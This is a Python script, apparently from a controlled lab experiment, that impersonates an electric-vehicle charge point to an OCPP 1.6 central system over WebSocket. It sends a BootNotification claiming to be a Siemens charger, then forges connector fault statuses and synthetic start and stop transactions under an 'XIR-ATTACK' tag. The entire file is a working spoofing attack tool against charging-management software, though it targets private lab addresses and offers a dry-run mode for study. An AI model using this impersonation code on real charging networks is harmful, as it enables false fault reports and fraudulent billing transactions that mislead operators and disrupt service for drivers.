#!/usr/bin/env python3
"""OCPP-XIR A4 impact client: forge a connector status or a synthetic transaction.
Connects like a4_impersonation.py. tx-stop touches ONLY the --tx id you pass.
Run on .30 in the venv; add --dry-run to print the frame without connecting."""
import argparse
import asyncio
import json
import time
import uuid
from datetime import datetime, timezone

DEFAULT_URL = "ws://192.168.100.20:8180/steve/websocket/CentralSystemService/XIR-CP01"


def record(event, **fields):
    print(json.dumps({"utc": datetime.now(timezone.utc).isoformat(),
                      "monotonic": time.monotonic(), "event": event, **fields}), flush=True)


def now_iso():
    return datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.%f")[:-3] + "Z"


def build_frames(args):
    mid = lambda p: p + uuid.uuid4().hex[:20]
    if args.mode == "status":
        return [("StatusNotification", [2, mid("A4-STATUS-"), "StatusNotification", {
            "connectorId": args.connector, "errorCode": args.error_code,
            "status": args.status, "timestamp": now_iso(),
            **({"info": args.info} if args.info else {})}])]
    if args.mode == "tx-start":
        return [("StartTransaction", [2, mid("A4-TXSTART-"), "StartTransaction", {
            "connectorId": args.connector, "idTag": args.id_tag,
            "meterStart": args.meter_start, "timestamp": now_iso()}])]
    if args.mode == "tx-stop":
        return [("StopTransaction", [2, mid("A4-TXSTOP-"), "StopTransaction", {
            "transactionId": args.tx, "meterStop": args.meter_stop,
            "timestamp": now_iso(), "reason": args.reason}])]
    raise SystemExit("unknown mode")


async def send(ws, message):
    await ws.send(json.dumps(message))
    record("sent", message=message)


async def receive(ws, timeout):
    raw = await asyncio.wait_for(ws.recv(), timeout)
    record("received", raw=raw)
    message = json.loads(raw)
    if isinstance(message, list) and message and message[0] == 2:
        request_id, action = message[1], message[2]
        payload = message[3] if len(message) > 3 else {}
        if action == "GetConfiguration":
            await send(ws, [3, request_id, {"configurationKey": [], "unknownKey": payload.get("key", [])}])
        else:
            await send(ws, [4, request_id, "NotSupported", "Controlled laboratory client", {}])
    return message


async def wait_reply(ws, request_id, timeout=20):
    deadline = time.monotonic() + timeout
    while True:
        remaining = deadline - time.monotonic()
        if remaining <= 0:
            raise TimeoutError("No matching OCPP reply within the timeout")
        message = await receive(ws, remaining)
        if isinstance(message, list) and len(message) >= 3 and message[0] in (3, 4) and message[1] == request_id:
            return message


async def run(args):
    frames = build_frames(args)
    record("experiment_started", mode=args.mode, url=args.url,
           expected_station_ip="192.168.100.10", test_client_ip=args.local_addr)
    if args.dry_run:
        for label, fr in frames:
            record("dry_run_frame", label=label, frame=fr)
            print("\n--- " + label + " CALL that would be sent ---\n" + json.dumps(fr))
        return

    from websockets.asyncio.client import connect
    async with connect(args.url, subprotocols=["ocpp1.6"], compression=None, proxy=None,
                       local_addr=(args.local_addr, 0), open_timeout=10, close_timeout=5) as ws:
        record("websocket_connected", local_endpoint=ws.local_address,
               remote_endpoint=ws.remote_address, subprotocol=ws.subprotocol)
        if ws.subprotocol != "ocpp1.6":
            raise RuntimeError("OCPP 1.6 subprotocol was not negotiated")

        if args.boot:
            boot_id = "A4-BOOT-" + uuid.uuid4().hex[:20]
            await send(ws, [2, boot_id, "BootNotification",
                            {"chargePointModel": "SIEMENSXX213", "chargePointVendor": "SIEMENS"}])
            reply = await wait_reply(ws, boot_id)
            accepted = reply[0] == 3 and isinstance(reply[2], dict) and reply[2].get("status") == "Accepted"
            record("boot_result", accepted=accepted, message_id=boot_id, reply=reply)
            if not accepted:
                record("experiment_stopping", reason="BootNotification not accepted")
                return

        for label, fr in frames:
            await send(ws, fr)
            reply = await wait_reply(ws, fr[1])
            record("forged_message_result", label=label, message_id=fr[1], reply=reply)
            if args.mode == "tx-start":
                tx = reply[2].get("transactionId") if reply[0] == 3 and isinstance(reply[2], dict) else None
                id_status = (reply[2].get("idTagInfo") or {}).get("status") if reply[0] == 3 else None
                record("transaction_created", transaction_id=tx, id_tag_status=id_status)
                print("\n==== TRANSACTION_ID=" + str(tx) + "  (idTagInfo status: " + str(id_status) + ") ====")
                print("Snapshot the OPEN transaction now, then stop it with:  a4_impact.py tx-stop --tx " + str(tx))

        if args.hold > 0:
            record("holding_open", seconds=args.hold)
            deadline = time.monotonic() + args.hold
            while time.monotonic() < deadline:
                try:
                    await receive(ws, max(0.01, deadline - time.monotonic()))
                except asyncio.TimeoutError:
                    break
        record("planned_disconnect")
    record("experiment_finished")


def main():
    common = argparse.ArgumentParser(add_help=False)
    common.add_argument("--url", default=DEFAULT_URL)
    common.add_argument("--local-addr", default="192.168.100.30")
    common.add_argument("--dry-run", action="store_true")
    common.add_argument("--hold", type=float, default=0.0)
    common.add_argument("--no-boot", dest="boot", action="store_false")
    common.add_argument("--with-boot", dest="boot", action="store_true")

    p = argparse.ArgumentParser(description=__doc__)
    sub = p.add_subparsers(dest="mode", required=True)

    s = sub.add_parser("status", parents=[common])
    s.add_argument("--connector", type=int, default=1)
    s.add_argument("--status", default="Faulted")
    s.add_argument("--error-code", default="GroundFailure")
    s.add_argument("--info", default=None)
    s.set_defaults(boot=True)

    ts = sub.add_parser("tx-start", parents=[common])
    ts.add_argument("--connector", type=int, default=1)
    ts.add_argument("--id-tag", default="XIR-ATTACK")
    ts.add_argument("--meter-start", type=int, default=0)
    ts.set_defaults(boot=True)

    tp = sub.add_parser("tx-stop", parents=[common])
    tp.add_argument("--tx", type=int, required=True)
    tp.add_argument("--meter-stop", type=int, default=0)
    tp.add_argument("--reason", default="Local")
    tp.set_defaults(boot=False)

    args = p.parse_args()
    try:
        asyncio.run(run(args))
    except Exception as exc:
        record("experiment_error", error_type=type(exc).__name__, detail=str(exc))
        raise SystemExit(1)


if __name__ == "__main__":
    main()
